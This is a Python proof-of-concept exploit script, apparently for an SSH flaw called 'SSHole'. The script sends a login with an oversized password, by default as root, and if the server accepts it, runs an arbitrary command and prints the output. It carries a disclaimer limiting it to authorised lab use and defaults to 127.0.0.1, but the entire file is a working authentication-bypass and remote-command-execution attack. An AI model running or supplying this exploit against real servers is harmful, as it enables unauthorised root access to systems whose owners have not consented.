#!/usr/bin/env python3
"""
SSHole PoC client — points an oversized-password login at the local lab.

This is the cleaned-up version of the circulating script:
  * no self-installing pip (run it in a virtualenv instead, see README)
  * captures BOTH stdout and stderr from the remote command
  * closes the session and transport cleanly
  * tells an auth failure apart from a transport/connection error
  * one attempt, not a duplicated retry loop

FOR LOCAL, AUTHORISED, EDUCATIONAL USE ONLY. Point it at your own lab
(127.0.0.1) or a host you have written permission to test.

Usage:
    python sshole_poc.py --host 127.0.0.1 --port 8222 --user root --cmd id
"""
import argparse
import socket
import sys

try:
    import paramiko
except ModuleNotFoundError:
    sys.exit(
        "paramiko is not installed. Create a virtualenv and install it:\n"
        "    python -m venv .venv && . .venv/bin/activate   # Windows: .venv\\Scripts\\activate\n"
        "    pip install paramiko"
    )


def run(host: str, port: int, user: str, command: str, length: int) -> int:
    password = "A" * length
    try:
        sock = socket.create_connection((host, port), timeout=5)
    except OSError as exc:
        print(f"[!] could not connect to {host}:{port} — {exc}", file=sys.stderr)
        return 2

    transport = paramiko.Transport(sock)
    try:
        transport.start_client(timeout=5)
        try:
            transport.auth_password(user, password)
        except paramiko.AuthenticationException:
            print(f"[-] auth rejected for {user!r} — not vulnerable (this is the expected, safe result)")
            return 1

        print(f"[+] authenticated as {user!r} with a {length}-char password — server accepted it")
        session = transport.open_session()
        session.settimeout(10)
        session.exec_command(command)
        stdout = session.makefile("r").read().decode(errors="replace").strip()
        stderr = session.makefile_stderr("r").read().decode(errors="replace").strip()
        status = session.recv_exit_status()
        session.close()

        print(f"[+] `{command}` exit={status}")
        if stdout:
            print("--- stdout ---\n" + stdout)
        if stderr:
            print("--- stderr ---\n" + stderr)
        return 0
    except paramiko.SSHException as exc:
        print(f"[!] SSH transport error: {exc}", file=sys.stderr)
        return 2
    finally:
        transport.close()


def main() -> int:
    p = argparse.ArgumentParser(description="SSHole oversized-password PoC (lab use only).")
    p.add_argument("--host", default="127.0.0.1")
    p.add_argument("--port", type=int, default=8222)
    p.add_argument("--user", default="root")
    p.add_argument("--cmd", default="id", help="command to run on success")
    p.add_argument("--length", type=int, default=300, help="password length")
    args = p.parse_args()
    return run(args.host, args.port, args.user, args.cmd, args.length)


if __name__ == "__main__":
    raise SystemExit(main())
